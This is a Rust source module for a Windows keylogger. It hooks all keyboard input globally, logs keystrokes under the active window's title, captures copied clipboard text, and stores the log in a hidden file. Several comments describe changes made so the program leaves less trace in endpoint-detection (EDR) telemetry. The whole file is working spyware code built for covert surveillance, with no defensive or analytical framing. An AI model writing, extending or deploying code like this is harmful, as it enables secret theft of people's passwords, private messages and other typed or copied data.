//! Global keyboard hook, keylog sanitizer, clipboard watcher and active-window info.

use crate::globals;
use crate::utils::{self, log_message};
use chrono::Local;
use regex::Regex;
use std::io::Write;
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};
use windows_sys::Win32::Foundation::{CloseHandle, LPARAM, LRESULT, RECT, WPARAM};
use windows_sys::Win32::System::DataExchange::{
    CloseClipboard, GetClipboardData, GetClipboardSequenceNumber, OpenClipboard,
};
use windows_sys::Win32::System::Memory::{GlobalLock, GlobalUnlock};
use windows_sys::Win32::System::Threading::{OpenProcess, QueryFullProcessImageNameW};
use windows_sys::Win32::UI::Shell::SHQueryUserNotificationState;
use windows_sys::Win32::UI::Input::KeyboardAndMouse::{
    GetKeyboardLayout, GetKeyboardState, ToUnicodeEx,
};
use windows_sys::Win32::UI::WindowsAndMessaging::*;

// ---------------------------------------------------------------------------
// Keylog text sanitizer (mirrors process_keylog_text)
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// Compiled regexes (built once – process_keylog_text used to recompile 37
// regexes on every flush) shared by the sanitizer below.
// ---------------------------------------------------------------------------

/// Noise tokens removed from the keylog text, in the same order as the Python original.
const NOISE_TOKENS: [&str; 16] = [
    "esc",
    "caps_lock",
    "right_shift",
    "left_shift",
    "right_alt",
    "left_alt",
    "ctrlc",
    "ctrlv",
    "ctrlz",
    "alttab",
    "print_screen",
    "backspace",
    "left_windows",
    "end",
    "delete",
    "ctrl",
];

/// `(?i)\[(?:esc|caps_lock|...)\]|\b(?:esc|caps_lock|...)\b` – every noise token
/// (bracketed or whole-word) removed in a single pass.
fn noise_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        let alternatives = NOISE_TOKENS
            .iter()
            .map(|t| regex::escape(t))
            .collect::<Vec<_>>()
            .join("|");
        Regex::new(&format!(
            r"(?i)\[(?:{alt})\]|\b(?:{alt})\b",
            alt = alternatives
        ))
        .unwrap()
    })
}

/// Literal `\xNN` escapes of control characters (all but `\x09`, `\x0a`, `\x0d`).
fn hex_escape_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)\\x(?:0[0-8bcef]|1[0-9a-f])").unwrap())
}

/// `[enter]`, `[space]`, `[tab]`, `[shift2]`, `[shift4]` in one pass.
fn special_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)\[(enter|space|tab|shift2|shift4)\]").unwrap())
}

/// Runs of consecutive `[⌫]` tokens (compressed to `[⌫N]`).
fn backspace_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?:\[⌫\])+").unwrap())
}

pub fn process_keylog_text(raw_text: &str) -> String {
    if raw_text.is_empty() {
        return String::new();
    }
    // 1. Drop control chars except \n \r \t
    let mut cleaned: String = raw_text
        .chars()
        .filter(|c| (*c as u32) >= 32 || *c == '\n' || *c == '\r' || *c == '\t')
        .collect();

    // 2. Drop literal \xNN escapes for control chars (except 09, 0a, 0d). The bare
    // control characters themselves are already gone thanks to step 1.
    cleaned = hex_escape_re().replace_all(&cleaned, "").into_owned();

    // 3. Remove noise tokens (bracketed or whole-word, case-insensitive)
    cleaned = noise_re().replace_all(&cleaned, "").into_owned();

    // 4. Compress consecutive [⌫] tokens into [⌫N]
    cleaned = backspace_re()
        .replace_all(&cleaned, |caps: &regex::Captures| {
            let m = caps.get(0).map(|m| m.as_str()).unwrap_or("");
            let count = m.matches("[⌫]").count();
            if count > 1 {
                format!("[⌫{}]", count)
            } else {
                "[⌫]".to_string()
            }
        })
        .into_owned();

    // 5. Replace bracketed special tokens
    cleaned = special_re()
        .replace_all(&cleaned, |caps: &regex::Captures| {
            let name = caps.get(1).map(|m| m.as_str()).unwrap_or("");
            match name.to_ascii_lowercase().as_str() {
                "enter" => "\n",
                "space" => " ",
                "tab" => "[tab]",
                "shift2" => "@",
                "shift4" => "$",
                _ => "",
            }
        })
        .into_owned();

    // 6. HTML-escape (quotes untouched)
    utils::html_escape(&cleaned)
}

// ---------------------------------------------------------------------------
// Virtual-key -> pynput style key name / character
// ---------------------------------------------------------------------------

fn special_key_name(vk: u32) -> Option<&'static str> {
    match vk {
        0x11 | 0xA2 | 0xA3 => Some("Key.ctrl_l"),
        0x1B => Some("Key.esc"),
        0x14 => Some("Key.caps_lock"),
        0x10 | 0xA0 | 0xA1 => Some("Key.shift"),
        0x12 | 0xA4 | 0xA5 => Some("Key.alt"),
        0x5B => Some("Key.cmd_l"),
        0x5C | 0x5D => Some("Key.cmd_r"),
        0x0D => Some("Key.enter"),
        0x20 => Some("Key.space"),
        0x09 => Some("Key.tab"),
        0x08 => Some("Key.backspace"),
        0x23 => Some("Key.end"),
        0x2E => Some("Key.delete"),
        0x2C => Some("Key.print_screen"),
        0x21 => Some("Key.page_up"),
        0x22 => Some("Key.page_down"),
        0x24 => Some("Key.home"),
        0x25 => Some("Key.left"),
        0x26 => Some("Key.up"),
        0x27 => Some("Key.right"),
        0x28 => Some("Key.down"),
        0x2D => Some("Key.insert"),
        0x90 => Some("Key.num_lock"),
        0x91 => Some("Key.scroll_lock"),
        0x13 => Some("Key.pause"),
        _ => None,
    }
}

fn vk_to_char(vk: u32, scan: u32) -> Option<char> {
    unsafe {
        let mut state = [0u8; 256];
        if GetKeyboardState(state.as_mut_ptr()) == 0 {
            return None;
        }
        let mut buf = [0u16; 8];
        let hkl = GetKeyboardLayout(0);
        let n = ToUnicodeEx(vk, scan, state.as_ptr(), buf.as_mut_ptr(), 8, 0, hkl);
        if n == 1 {
            char::from_u32(buf[0] as u32)
        } else {
            None
        }
    }
}

/// Fallback for the `<vk>` tokens pynput emits when a key has no character
/// (e.g. numpad digits while NumLock is off).
fn numpad_token(vk: u32) -> Option<&'static str> {
    match vk {
        96..=105 => match vk - 96 {
            0 => Some("0"),
            1 => Some("1"),
            2 => Some("2"),
            3 => Some("3"),
            4 => Some("4"),
            5 => Some("5"),
            6 => Some("6"),
            7 => Some("7"),
            8 => Some("8"),
            _ => Some("9"),
        },
        110 => Some("."),
        107 => Some("+"),
        109 => Some("-"),
        106 => Some("*"),
        111 => Some("/"),
        _ => None,
    }
}

// ---------------------------------------------------------------------------
// Active window info
// ---------------------------------------------------------------------------

/// Everything the keylogger needs to know about the foreground window. All the string
/// parsing (`app.exe - Title` → `Title`, lowercase process name, …) is done once per
/// cache refresh instead of on every keystroke, where it used to allocate 4–6 Strings
/// per key press.
pub struct WindowSnapshot {
    /// Header shown in the keylog when the foreground window changes.
    pub display_title: String,
    /// Fullscreen game / presentation mode – keystrokes are dropped.
    pub is_game: bool,
}

pub fn get_active_window_cached() -> Arc<WindowSnapshot> {
    let now = Instant::now();
    // One lock for read + refresh: only the keylog hook thread calls this, so holding
    // it across the lookup keeps the cache consistent and saves a second lock.
    let mut cache = globals::g().window_cache.lock().unwrap();
    if let Some((ts, snap)) = &*cache {
        if now.duration_since(*ts) < Duration::from_millis(1000) {
            // Arc clone: nothing is allocated on the keystroke path.
            return Arc::clone(snap);
        }
    }
    let snap = Arc::new(get_active_window_info());
    *cache = Some((now, Arc::clone(&snap)));
    snap
}

/// Title used as the keylog header: strips the `app.exe - ` / `app | ` prefix that
/// browsers and editors put in front of the document, falling back to the process name.
fn display_title_for(proc_name: &str, title: &str) -> String {
    let mut clean_title = title.trim().to_string();
    let proc_base = proc_name.to_lowercase().replace(".exe", "");
    if clean_title.contains(" | ") {
        let mut parts = clean_title.splitn(2, " | ");
        let first = parts.next().unwrap_or("").to_string();
        let rest = parts.next().unwrap_or("").to_string();
        let first_l = first.to_lowercase();
        if first_l.ends_with(".exe") || (!proc_name.is_empty() && first_l == proc_base) {
            clean_title = rest.trim().to_string();
        }
    } else if clean_title.contains(" - ")
        && !proc_base.is_empty()
        && clean_title
            .to_lowercase()
            .starts_with(&format!("{} - ", proc_base))
    {
        if let Some(idx) = clean_title.find(" - ") {
            clean_title = clean_title[idx + 3..].trim().to_string();
        }
    }

    if !clean_title.is_empty() {
        clean_title
    } else if proc_name.to_lowercase().ends_with(".exe") && proc_name.len() >= 4 {
        proc_name[..proc_name.len() - 4].to_string()
    } else {
        proc_name.to_string()
    }
}

fn get_active_window_info() -> WindowSnapshot {
    unsafe {
        let hwnd = GetForegroundWindow();
        if hwnd.is_null() {
            return WindowSnapshot {
                display_title: String::new(),
                is_game: false,
            };
        }
        let mut title = String::new();
        let len = GetWindowTextLengthW(hwnd);
        if len > 0 {
            let mut buf: Vec<u16> = vec![0u16; (len + 1) as usize];
            let n = GetWindowTextW(hwnd, buf.as_mut_ptr(), len + 1);
            if n > 0 {
                title = String::from_utf16_lossy(&buf[..n as usize]).trim().to_string();
            }
        }

        let mut pid: u32 = 0;
        GetWindowThreadProcessId(hwnd, &mut pid);
        let mut proc_name = String::new();
        if pid != 0 {
            let h = OpenProcess(0x1000 | 0x0400, 0, pid);
            if !h.is_null() {
                let mut name_buf = [0u16; 1024];
                let mut size: u32 = 1024;
                if QueryFullProcessImageNameW(h, 0, name_buf.as_mut_ptr(), &mut size) != 0 {
                    let full = String::from_utf16_lossy(&name_buf[..size as usize]);
                    proc_name = utils::basename(&full);
                }
                CloseHandle(h);
            }
        }

        // Fullscreen game / D3D / presentation mode check
        let mut is_game = false;
        let mut pstate: i32 = 0;
        if SHQueryUserNotificationState(&mut pstate) == 0 && (pstate == 2 || pstate == 3) {
            is_game = true;
        }
        if !is_game {
            let mut rect: RECT = std::mem::zeroed();
            if GetWindowRect(hwnd, &mut rect) != 0 {
                let screen_w = GetSystemMetrics(SM_CXSCREEN);
                let screen_h = GetSystemMetrics(SM_CYSCREEN);
                let w = rect.right - rect.left;
                let h = rect.bottom - rect.top;
                let style = GetWindowLongW(hwnd, GWL_STYLE);
                const WS_CAPTION: i32 = 0x00C0_0000;
                if w >= screen_w && h >= screen_h && (style & WS_CAPTION) == 0 {
                    let ignored = [
                        "explorer.exe",
                        "progman",
                        "searchhost.exe",
                        "shellexperiencehost.exe",
                        "startmenuexperiencehost.exe",
                        "",
                    ];
                    let lower = proc_name.to_lowercase();
                    if !ignored.contains(&lower.as_str()) {
                        is_game = true;
                    }
                }
            }
        }
        WindowSnapshot {
            display_title: display_title_for(&proc_name, &title),
            is_game,
        }
    }
}

// ---------------------------------------------------------------------------
// Clipboard watcher
// ---------------------------------------------------------------------------

pub fn get_clipboard() -> String {
    unsafe {
        if OpenClipboard(std::ptr::null_mut()) == 0 {
            return String::new();
        }
        let mut out = String::new();
        let h = GetClipboardData(13); // CF_UNICODETEXT
        if !h.is_null() {
            let ptr = GlobalLock(h) as *const u16;
            if !ptr.is_null() {
                let mut len = 0usize;
                while *ptr.add(len) != 0 && len < 1_000_000 {
                    len += 1;
                }
                if len > 0 {
                    let slice = std::slice::from_raw_parts(ptr, len);
                    out = String::from_utf16_lossy(slice);
                }
                GlobalUnlock(h);
            }
        }
        CloseClipboard();
        out.trim().to_string()
    }
}

fn check_clipboard_async() {
    if globals::is_paused() {
        return;
    }
    // Fast path: `GetClipboardSequenceNumber` only advances when the clipboard content
    // changes, so an unchanged number means the 250 ms delay and
    // OpenClipboard/GetClipboardData would just return the same text again.
    if unsafe { GetClipboardSequenceNumber() } == globals::clipboard_seq() {
        return;
    }
    std::thread::sleep(Duration::from_millis(250));
    let content = get_clipboard();
    // Sampled after reading so a copy made during the 250 ms delay is not missed.
    globals::set_clipboard_seq(unsafe { GetClipboardSequenceNumber() });
    if content.is_empty() {
        return;
    }
    let len = content.chars().count();
    if len > 500 {
        return;
    }
    {
        let mut last = globals::g().last_clipboard.lock().unwrap();
        if content == *last {
            return;
        }
        *last = content.clone();
    }
    let stamp = Local::now().format("%H:%M:%S").to_string();
    buffer_keylog_parts(&["\n\n[CLIPBOARD COPIED - ", &stamp, "]\n", &content, "\n\n"]);
    log_message(&format!("Clipboard captured: {} characters", len));
}

/// Single clipboard worker. Checking used to spawn a brand new thread on every Ctrl
/// press (`CreateThread` per keystroke showed up in EDR telemetry); the bounded channel
/// keeps the old debounce – while a check is pending, further presses are dropped.
fn clipboard_worker() -> &'static std::sync::mpsc::SyncSender<()> {
    static TX: OnceLock<std::sync::mpsc::SyncSender<()>> = OnceLock::new();
    TX.get_or_init(|| {
        let (tx, rx) = std::sync::mpsc::sync_channel::<()>(1);
        std::thread::spawn(move || {
            for _ in rx.iter() {
                if std::panic::catch_unwind(check_clipboard_async).is_err() {
                    log_message("Clipboard worker panicked");
                }
            }
        });
        tx
    })
}

/// Debounced clipboard capture: at most one check pending at a time.
pub fn schedule_clipboard_check() {
    if globals::is_paused() {
        return;
    }
    let _ = clipboard_worker().try_send(());
}

// ---------------------------------------------------------------------------
// Key press handling (mirrors on_press)
// ---------------------------------------------------------------------------

pub fn on_press(vk: u32, scan: u32) {
    if globals::is_paused() {
        return;
    }

    // A typed character is encoded into this stack buffer, and every other key name is
    // a `&'static str`, so the hook path below allocates nothing at all – only a
    // window-title change does (see write_keylog).
    let mut one = [0u8; 4];
    let raw: &str = match special_key_name(vk) {
        Some(name) => name,
        None => match vk_to_char(vk, scan) {
            Some(c) => c.encode_utf8(&mut one),
            None => match numpad_token(vk) {
                Some(tok) => tok,
                None => return,
            },
        },
    };

    // Ignore non-ASCII characters (Vietnamese accented characters / Unicode)
    if !raw.is_ascii() && raw.chars().count() == 1 {
        return;
    }

    if matches!(raw, "Key.ctrl_l" | "Key.ctrl_r" | "Key.ctrl") {
        // Only the clipboard check needs the window info here (kept from the old
        // "no clipboard capture while a game is fullscreen" behaviour).
        if !get_active_window_cached().is_game {
            schedule_clipboard_check();
        }
        return;
    }

    if matches!(
        raw,
        "Key.esc"
            | "Key.caps_lock"
            | "Key.shift"
            | "Key.shift_l"
            | "Key.shift_r"
            | "Key.alt"
            | "Key.alt_l"
            | "Key.alt_r"
            | "Key.alt_gr"
            | "Key.cmd"
            | "Key.cmd_l"
            | "Key.cmd_r"
    ) {
        return;
    }

    let key_str: &str = match raw {
        "Key.enter" => "[enter]",
        "Key.space" => "[space]",
        "Key.tab" => "[tab]",
        "Key.backspace" => "[⌫]",
        "Key.end" => "[end]",
        "Key.delete" => "[delete]",
        "Key.print_screen" => "[print_screen]",
        "\u{3}" | "\\x03" | "\u{16}" | "\\x16" | "\u{1a}" | "\\x1a" | "\u{1}" | "\\x01"
        | "\u{18}" | "\\x18" => return,
        other => other,
    };

    if key_str.starts_with("Key.") {
        return;
    }

    if key_str.chars().count() == 1 {
        let code = key_str.chars().next().unwrap() as u32;
        if code < 32 && !matches!(key_str, "\n" | "\r" | "\t") {
            return;
        }
    }

    // Only keystrokes that are really written pay for the active-window lookup
    // (GetForegroundWindow + OpenProcess + notification state, cached for 1s).
    let snap = get_active_window_cached();
    if snap.is_game {
        return;
    }
    write_keylog(&snap, key_str);
}

fn write_keylog(snap: &WindowSnapshot, key_str: &str) {
    // A new header is only emitted when the foreground window actually changed.
    let mut new_window = false;
    if !snap.display_title.is_empty() {
        let mut last = globals::g().last_window.lock().unwrap();
        if *last != snap.display_title {
            *last = snap.display_title.clone();
            new_window = true;
        }
    }

    // Staged in RAM and written to disk in batches (see buffer_keylog_parts) – the
    // pieces are appended straight to the buffer, so no String is built per keystroke.
    if new_window {
        buffer_keylog_parts(&["\n\n[", &snap.display_title, "]\n", key_str]);
    } else {
        buffer_keylog_parts(&[key_str]);
    }
}

// ---------------------------------------------------------------------------
// Batched keylog buffer
// ---------------------------------------------------------------------------

/// Keystrokes are staged in RAM and appended to `keylog_buffer_path()` in batches:
/// a `CreateFile` + write per keystroke was slow and showed up in EDR telemetry.
struct KeylogBuf {
    data: Vec<u8>,
    last_flush: Instant,
}

static KEYLOG_BUF: OnceLock<Mutex<KeylogBuf>> = OnceLock::new();

/// Flush once this many bytes are staged ...
const KEYLOG_FLUSH_BYTES: usize = 4096;
/// ... or once this much time passed since the previous write.
const KEYLOG_FLUSH_INTERVAL: Duration = Duration::from_secs(15);
/// How often the background flusher checks the time threshold.
const KEYLOG_FLUSH_TICK: Duration = Duration::from_secs(3);

fn keylog_buf() -> &'static Mutex<KeylogBuf> {
    KEYLOG_BUF.get_or_init(|| {
        Mutex::new(KeylogBuf {
            data: Vec::with_capacity(KEYLOG_FLUSH_BYTES),
            last_flush: Instant::now(),
        })
    })
}

/// Append text to the RAM buffer and write it to disk when the size/time threshold
/// is reached. Starts the background flusher so text is not held in RAM forever
/// when the user stops typing. Test helper: production code appends pieces through
/// [`buffer_keylog_parts`].
#[cfg(test)]
fn buffer_keylog_text(text: &str) {
    buffer_keylog_parts(&[text]);
}

/// Appends the pieces one after another without building an intermediate `String`
/// (the hook calls this on every keystroke).
fn buffer_keylog_parts(parts: &[&str]) {
    ensure_flusher();
    let mut buf = keylog_buf().lock().unwrap();
    for part in parts {
        buf.data.extend_from_slice(part.as_bytes());
    }
    let due =
        buf.data.len() >= KEYLOG_FLUSH_BYTES || buf.last_flush.elapsed() >= KEYLOG_FLUSH_INTERVAL;
    if due {
        flush_locked(&mut buf);
    }
}

/// Write the RAM buffer to disk (appending) and clear it on success. On failure the
/// data stays in RAM and is retried on the next tick.
fn flush_locked(buf: &mut KeylogBuf) {
    buf.last_flush = Instant::now();
    if buf.data.is_empty() {
        return;
    }
    let path = utils::keylog_buffer_path();
    let existed = std::path::Path::new(&path).exists();
    match std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(&path)
    {
        Ok(mut f) => {
            if f.write_all(&buf.data).is_ok() {
                buf.data.clear();
                drop(f);
                if !existed {
                    // Newly created buffer file: hide it right away.
                    utils::hide_path(&path, false);
                }
            }
        }
        Err(_) => {}
    }
}

/// Flush the RAM buffer if its time threshold elapsed (called by the flusher thread).
fn flush_if_due() {
    let mut buf = keylog_buf().lock().unwrap();
    if !buf.data.is_empty() && buf.last_flush.elapsed() >= KEYLOG_FLUSH_INTERVAL {
        flush_locked(&mut buf);
    }
}

/// Start the single background flusher thread (once per process).
fn ensure_flusher() {
    static FLUSHER: OnceLock<()> = OnceLock::new();
    FLUSHER.get_or_init(|| {
        std::thread::spawn(|| loop {
            std::thread::sleep(KEYLOG_FLUSH_TICK);
            flush_if_due();
        });
    });
}

/// Flush the RAM buffer, then atomically take everything captured so far: the buffer
/// file is renamed to a temp file and read+deleted so no keystroke is lost. Returns
/// the raw (unsanitized) keylog text.
pub fn take_keylog_text() -> String {
    let mut buf = keylog_buf().lock().unwrap();
    flush_locked(&mut buf);

    let buffer_path = utils::keylog_buffer_path();
    let temp_path = utils::keylog_temp_path();
    let buffer_size = std::fs::metadata(&buffer_path).map(|m| m.len()).unwrap_or(0);
    if buffer_size > 0 {
        if let Err(e) = std::fs::rename(&buffer_path, &temp_path) {
            log_message(&format!("Error renaming keylog buffer: {}", e));
        }
    }
    if !std::path::Path::new(&temp_path).exists() {
        return String::new();
    }
    match std::fs::read_to_string(&temp_path) {
        Ok(raw) => {
            let _ = std::fs::remove_file(&temp_path);
            raw
        }
        Err(e) => {
            log_message(&format!("Error processing temp keylog buffer: {}", e));
            String::new()
        }
    }
}

// ---------------------------------------------------------------------------
// Low-level keyboard hook (mirrors pynput Listener + win32_event_filter)
// ---------------------------------------------------------------------------

unsafe extern "system" fn keyboard_proc(code: i32, wparam: WPARAM, lparam: LPARAM) -> LRESULT {
    if code >= 0 {
        let kb = *(lparam as *const KBDLLHOOKSTRUCT);
        let msg = wparam as u32;
        if msg == WM_KEYDOWN || msg == WM_SYSKEYDOWN {
            // LLKHF_INJECTED (0x10) / LLKHF_LOWER_IL_INJECTED (0x02): ignore synthetic presses
            if (kb.flags & 0x12) == 0 {
                let vk = kb.vkCode;
                let scan = kb.scanCode;
                let _ = std::panic::catch_unwind(|| on_press(vk, scan));
            }
        }
    }
    CallNextHookEx(std::ptr::null_mut(), code, wparam, lparam)
}

/// Runs the message loop that keeps the low-level hook alive. Returns when the hook
/// could not be installed or the loop ended, so the supervisor can restart it.
pub fn keylog_thread() {
    log_message("Keylogger listener thread started");
    ensure_flusher();
    let buffer_path = utils::keylog_buffer_path();
    if !std::path::Path::new(&buffer_path).exists() {
        let _ = std::fs::write(&buffer_path, "");
        utils::hide_path(&buffer_path, false);
    }

    unsafe {
        let hook = SetWindowsHookExW(WH_KEYBOARD_LL, Some(keyboard_proc), std::ptr::null_mut(), 0);
        if hook.is_null() {
            log_message("SetWindowsHookExW(WH_KEYBOARD_LL) failed");
            std::thread::sleep(Duration::from_secs(5));
            return;
        }
        let mut msg: MSG = std::mem::zeroed();
        while GetMessageW(&mut msg, std::ptr::null_mut(), 0, 0) > 0 {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        UnhookWindowsHookEx(hook);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn keylog_drops_noise_tokens_and_hex_escapes() {
        // Control char + bracketed noise + `\xNN` escape (except 09/0a/0d).
        assert_eq!(
            process_keylog_text("\x07[ESC]a[CTRL]bc\\x1b d\\x09e\n"),
            "abc d\\x09e\n"
        );
        // Whole-word noise is removed, longer words are kept.
        assert_eq!(
            process_keylog_text("the end of ctrlx ctrl"),
            "the  of ctrlx "
        );
    }

    #[test]
    fn keylog_compresses_backspaces_and_maps_specials() {
        let raw = "[⌫][⌫][⌫]x[enter][space]y[tab][shift2][shift4]";
        assert_eq!(process_keylog_text(raw), "[⌫3]x\n y[tab]@$");
    }

    #[test]
    fn keylog_escapes_html() {
        assert_eq!(process_keylog_text("a<b&c"), "a&lt;b&amp;c");
    }

    #[test]
    fn keylog_buffer_batches_and_drains() {
        std::fs::create_dir_all(utils::storage()).ok();
        let _ = std::fs::remove_file(utils::keylog_buffer_path());

        // Small chunk: below both thresholds, so it stays in RAM (nothing on disk).
        buffer_keylog_text("ab");
        let on_disk = std::fs::metadata(utils::keylog_buffer_path())
            .map(|m| m.len())
            .unwrap_or(0);
        assert_eq!(on_disk, 0);

        // Big chunk: crosses the size threshold and both chunks are written in one go;
        // take_keylog_text() drains everything (RAM + file).
        let big = "x".repeat(KEYLOG_FLUSH_BYTES + 1);
        buffer_keylog_text(&big);
        let drained = take_keylog_text();
        assert!(drained.starts_with("ab"));
        assert_eq!(drained.len(), 2 + big.len());

        // Nothing left for the next flush.
        assert_eq!(take_keylog_text(), "");

        // The hook appends header + key as separate pieces (no String per keystroke):
        // the result must be exactly the concatenation.
        buffer_keylog_parts(&["\n\n[", "title", "]\n", "x"]);
        assert_eq!(take_keylog_text(), "\n\n[title]\nx");
        let _ = std::fs::remove_file(utils::keylog_buffer_path());
    }

    #[test]
    fn window_title_header_is_cleaned_like_before() {
        // "chrome - Document" loses the process prefix ...
        assert_eq!(display_title_for("chrome.exe", "chrome - Document"), "Document");
        // ... "explorer.exe | Documents" keeps the file-manager style prefix removal ...
        assert_eq!(display_title_for("explorer.exe", "explorer.exe | Documents"), "Documents");
        // ... and a plain title is kept as-is (trimmed).
        assert_eq!(
            display_title_for("notepad.exe", "  notes.txt - Notepad  "),
            "notes.txt - Notepad"
        );
        // No title at all → the process name without ".exe" is the header.
        assert_eq!(display_title_for("notepad.exe", ""), "notepad");
    }
}

